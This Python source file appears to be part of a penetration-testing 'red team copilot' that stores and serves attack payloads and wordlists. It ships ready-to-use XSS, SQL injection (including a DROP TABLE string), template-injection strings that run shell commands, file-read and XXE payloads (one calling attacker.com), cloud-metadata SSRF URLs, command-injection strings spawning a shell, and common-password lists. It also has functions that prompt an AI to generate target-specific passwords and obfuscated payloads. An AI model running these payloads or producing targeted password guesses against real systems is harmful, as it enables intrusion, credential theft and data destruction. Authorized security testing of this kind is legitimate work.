"""
Custom Payload & Wordlist Manager
───────────────────────────────────
Stores, organises, and retrieves:
  • Wordlists      — domain-specific bruteforce / fuzzing lists
  • Payloads       — XSS, SQLi, SSTI, command injection, XXE, etc.
  • Target lists   — IP/domain lists per engagement

All data stored as YAML in ~/.redteam_copilot/payloads/
The AI can generate target-specific wordlists based on recon data.

Usage:
    pm = PayloadManager()
    pm.add_wordlist("subdomains", ["api", "dev", "staging", "mail"], tags=["asm"])
    words = pm.get_wordlist("subdomains")
    pm.add_payload("xss", "<script>alert(1)</script>", category="basic")
    payloads = pm.get_payloads("xss")
    # AI-generated
    new_wl = pm.generate_wordlist_ai(ai_engine, recon_output, "passwords")
"""

from __future__ import annotations

import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

import yaml

from config.settings import CONFIG_DIR


PAYLOADS_DIR = CONFIG_DIR / "payloads"
WORDLISTS_DIR = CONFIG_DIR / "wordlists"


# ── Defaults shipped with the tool ────────────────────────────────────────────

DEFAULT_PAYLOADS = {
    "xss": [
        '<script>alert(document.domain)</script>',
        '"><script>alert(1)</script>',
        "'><img src=x onerror=alert(1)>",
        '<svg/onload=alert(1)>',
        'javascript:alert(1)',
        '{{7*7}}',           # SSTI canary
        '${7*7}',
        '#{7*7}',
        '<details open ontoggle=alert(1)>',
        '";alert(1)//',
    ],
    "sqli": [
        "' OR '1'='1",
        "' OR 1=1--",
        "' UNION SELECT NULL--",
        "'; DROP TABLE users--",
        "1' AND SLEEP(5)--",
        "1; WAITFOR DELAY '0:0:5'--",
        "' AND 1=CONVERT(int,@@version)--",
        "' OR 1=1 LIMIT 1--",
        "admin'--",
        "' OR ''='",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
        "<%= 7*7 %>",
        "{{config}}",
        "{{self.__class__.__mro__[1].__subclasses__()}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    ],
    "lfi": [
        "../../../../etc/passwd",
        "../../../../etc/shadow",
        "../../../../windows/system32/drivers/etc/hosts",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "/proc/self/environ",
        "php://filter/convert.base64-encode/resource=index.php",
        "file:///etc/passwd",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "http://attacker.com/xxe">]><root>&test;</root>',
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/",
        "http://169.254.169.254/latest/user-data",
        "http://localhost/",
        "http://[::1]/",
        "dict://127.0.0.1:6379/info",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_INFO",
    ],
    "cmd_injection": [
        "; id",
        "| id",
        "` id`",
        "$(id)",
        "; sleep 5",
        "|| sleep 5",
        "&& sleep 5",
        "\n/bin/sh -i",
    ],
    "nosqli": [
        '{"$gt": ""}',
        '{"$ne": null}',
        '{"$where": "sleep(5000)"}',
        '{"$regex": ".*"}',
        "' || 1==1//",
        "' || '1'=='1",
    ],
    "open_redirect": [
        "//evil.com",
        "https://evil.com",
        "/\\evil.com",
        "////evil.com",
        "https:evil.com",
        "%0d%0aLocation:%20https://evil.com",
    ],
}

DEFAULT_WORDLISTS = {
    "subdomains_common": [
        "www", "api", "dev", "staging", "test", "mail", "ftp", "smtp", "pop",
        "admin", "dashboard", "portal", "app", "mobile", "static", "cdn",
        "assets", "media", "upload", "download", "docs", "wiki", "blog",
        "shop", "store", "pay", "payment", "checkout", "auth", "login",
        "sso", "oauth", "vpn", "remote", "access", "internal", "intranet",
        "jenkins", "jira", "confluence", "gitlab", "git", "repo", "ci", "cd",
        "prod", "production", "uat", "qa", "pre-prod", "sandbox", "demo",
    ],
    "passwords_common": [
        "password", "Password1", "Password123", "admin", "Admin1",
        "welcome", "Welcome1", "letmein", "changeme", "123456",
        "qwerty", "abc123", "monkey", "dragon", "master",
        "company2024", "company2025", "Summer2024!", "Winter2024!",
    ],
    "api_endpoints": [
        "/api", "/api/v1", "/api/v2", "/api/v3",
        "/rest", "/graphql", "/gql", "/query",
        "/swagger", "/openapi.json", "/api-docs",
        "/health", "/status", "/ping", "/metrics",
        "/admin", "/dashboard", "/debug",
        "/users", "/user", "/accounts", "/account",
        "/login", "/logout", "/auth", "/token", "/refresh",
    ],
    "backup_files": [
        ".bak", ".backup", ".old", ".orig", ".copy", ".tmp",
        "backup.zip", "backup.tar.gz", "backup.sql",
        "db.sql", "database.sql", "dump.sql",
        ".git/config", ".env", ".env.bak", "config.php.bak",
    ],
}


# ── Data structures ────────────────────────────────────────────────────────────

@dataclass
class WordlistEntry:
    name: str
    items: list[str]
    tags: list[str] = field(default_factory=list)
    source: str = "custom"
    created_at: float = field(default_factory=time.time)
    description: str = ""


@dataclass
class PayloadEntry:
    name: str
    category: str
    payload: str
    description: str = ""
    encoding: str = "raw"   # raw / url / base64 / html
    tags: list[str] = field(default_factory=list)
    created_at: float = field(default_factory=time.time)


# ── Manager ────────────────────────────────────────────────────────────────────

class PayloadManager:

    def __init__(self):
        PAYLOADS_DIR.mkdir(parents=True, exist_ok=True)
        WORDLISTS_DIR.mkdir(parents=True, exist_ok=True)
        self._ensure_defaults()

    # ── Wordlists ───────────────────────────────────────────────────────────────

    def add_wordlist(
        self, name: str, items: list[str],
        tags: list[str] = None, description: str = "",
        source: str = "custom",
    ):
        path = WORDLISTS_DIR / f"{name}.yaml"
        data = {
            "name": name, "items": items,
            "tags": tags or [], "source": source,
            "description": description,
            "created_at": time.time(),
        }
        path.write_text(yaml.dump(data, default_flow_style=False), encoding="utf-8")

    def get_wordlist(self, name: str) -> list[str]:
        path = WORDLISTS_DIR / f"{name}.yaml"
        if path.exists():
            return yaml.safe_load(path.read_text(encoding="utf-8")).get("items", [])
        return []

    def get_wordlist_file(self, name: str) -> Optional[Path]:
        """Write wordlist to /tmp and return path (for tool --wordlist args)."""
        items = self.get_wordlist(name)
        if not items:
            return None
        tmp = Path(f"/tmp/rtcopilot_wl_{name}.txt")
        tmp.write_text("\n".join(items), encoding="utf-8")
        return tmp

    def list_wordlists(self) -> list[dict]:
        wls = []
        for p in WORDLISTS_DIR.glob("*.yaml"):
            try:
                d = yaml.safe_load(p.read_text(encoding="utf-8"))
                wls.append({
                    "name": d.get("name", p.stem),
                    "count": len(d.get("items", [])),
                    "tags": d.get("tags", []),
                    "source": d.get("source", "custom"),
                    "description": d.get("description", ""),
                })
            except Exception:
                continue
        return wls

    def append_to_wordlist(self, name: str, new_items: list[str]):
        existing = self.get_wordlist(name)
        combined = list(dict.fromkeys(existing + new_items))   # dedupe, preserve order
        self.add_wordlist(name, combined)

    def delete_wordlist(self, name: str):
        path = WORDLISTS_DIR / f"{name}.yaml"
        if path.exists():
            path.unlink()

    # ── Payloads ────────────────────────────────────────────────────────────────

    def add_payload(
        self, category: str, payload: str,
        description: str = "", encoding: str = "raw",
        tags: list[str] = None,
    ):
        path = PAYLOADS_DIR / f"{category}.yaml"
        existing = []
        if path.exists():
            try:
                existing = yaml.safe_load(path.read_text()) or []
            except Exception:
                existing = []
        existing.append({
            "payload": payload, "description": description,
            "encoding": encoding, "tags": tags or [],
            "created_at": time.time(),
        })
        path.write_text(yaml.dump(existing, default_flow_style=False), encoding="utf-8")

    def get_payloads(self, category: str) -> list[str]:
        path = PAYLOADS_DIR / f"{category}.yaml"
        if not path.exists():
            return DEFAULT_PAYLOADS.get(category, [])
        try:
            data = yaml.safe_load(path.read_text(encoding="utf-8")) or []
            return [item["payload"] for item in data if isinstance(item, dict)]
        except Exception:
            return DEFAULT_PAYLOADS.get(category, [])

    def get_payloads_file(self, category: str) -> Path:
        """Write payloads to /tmp file and return path."""
        payloads = self.get_payloads(category)
        tmp = Path(f"/tmp/rtcopilot_pl_{category}.txt")
        tmp.write_text("\n".join(payloads), encoding="utf-8")
        return tmp

    def list_categories(self) -> list[str]:
        cats = set(DEFAULT_PAYLOADS.keys())
        for p in PAYLOADS_DIR.glob("*.yaml"):
            cats.add(p.stem)
        return sorted(cats)

    def delete_category(self, category: str):
        path = PAYLOADS_DIR / f"{category}.yaml"
        if path.exists():
            path.unlink()

    # ── AI Generation ───────────────────────────────────────────────────────────

    def generate_wordlist_ai(
        self,
        ai_engine,
        recon_context: str,
        wordlist_type: str,
        target: str = "",
        count: int = 50,
    ) -> list[str]:
        """
        Ask the AI to generate a target-specific wordlist based on recon data.
        wordlist_type: "subdomains" | "passwords" | "directories" | "usernames" | "api_endpoints"
        """
        from ai_engine import AISession

        prompts = {
            "subdomains": f"Generate {count} subdomain prefixes for {target} based on the recon data. Think about their technology stack, company name, products, and services.",
            "passwords":  f"Generate {count} likely passwords for {target} based on the company name, technology, and any discovered information. Include variations with numbers and symbols.",
            "directories": f"Generate {count} likely directory/path names for {target} based on their tech stack and application type.",
            "usernames":  f"Generate {count} likely usernames/email prefixes for {target} based on naming conventions discovered.",
            "api_endpoints": f"Generate {count} likely API endpoint paths for {target} based on their application type and stack.",
        }

        prompt = f"""{prompts.get(wordlist_type, f'Generate {count} entries for {wordlist_type}')}

Target: {target}
Recon data:
{recon_context[:3000]}

Output ONLY a plain list, one entry per line. No explanations, no numbering, no comments."""

        sess = AISession(
            provider=ai_engine.provider_id,
            model=ai_engine.model,
            system_prompt="You are a wordlist generation expert for penetration testing. Generate realistic, targeted wordlists based on target intelligence.",
        )
        sess.add_user(prompt)

        try:
            response = ai_engine.chat(sess)
            items = [
                line.strip().lstrip("-•* ")
                for line in response.splitlines()
                if line.strip() and not line.strip().startswith("#")
            ]
            items = [i for i in items if 2 <= len(i) <= 64][:count]

            if items:
                name = f"ai_{wordlist_type}_{target.replace('.', '_')[:20]}"
                self.append_to_wordlist(name, items)

            return items
        except Exception:
            return []

    def generate_payloads_ai(
        self,
        ai_engine,
        finding_title: str,
        finding_description: str,
        payload_type: str,
        count: int = 20,
    ) -> list[str]:
        """
        Generate targeted payloads for a specific finding using AI.
        """
        from ai_engine import AISession

        prompt = f"""Generate {count} targeted {payload_type} payloads for this finding.

Finding: {finding_title}
Description: {finding_description[:300]}

Requirements:
- Each payload on its own line
- Payloads must be specifically crafted for this vulnerability type
- Include both basic and advanced/obfuscated variants
- No explanations, just the payloads

Output ONLY the payloads, one per line."""

        sess = AISession(
            provider=ai_engine.provider_id,
            model=ai_engine.model,
            system_prompt="You are a penetration testing payload expert. Generate precise, targeted payloads for authorized security testing.",
        )
        sess.add_user(prompt)

        try:
            response = ai_engine.chat(sess)
            payloads = [
                line.strip()
                for line in response.splitlines()
                if line.strip() and len(line.strip()) > 2
            ][:count]
            for p in payloads:
                self.add_payload(
                    category=f"ai_{payload_type}",
                    payload=p,
                    description=f"AI-generated for: {finding_title[:50]}",
                    tags=["ai-generated"],
                )
            return payloads
        except Exception:
            return []

    # ── Defaults bootstrap ──────────────────────────────────────────────────────

    def _ensure_defaults(self):
        for category, payloads in DEFAULT_PAYLOADS.items():
            path = PAYLOADS_DIR / f"{category}.yaml"
            if not path.exists():
                items = [{"payload": p, "description": "", "encoding": "raw",
                          "tags": ["default"], "created_at": time.time()}
                         for p in payloads]
                path.write_text(yaml.dump(items, default_flow_style=False), encoding="utf-8")

        for name, items in DEFAULT_WORDLISTS.items():
            path = WORDLISTS_DIR / f"{name}.yaml"
            if not path.exists():
                self.add_wordlist(name, items, source="default",
                                  description=f"Default {name.replace('_', ' ')} wordlist")
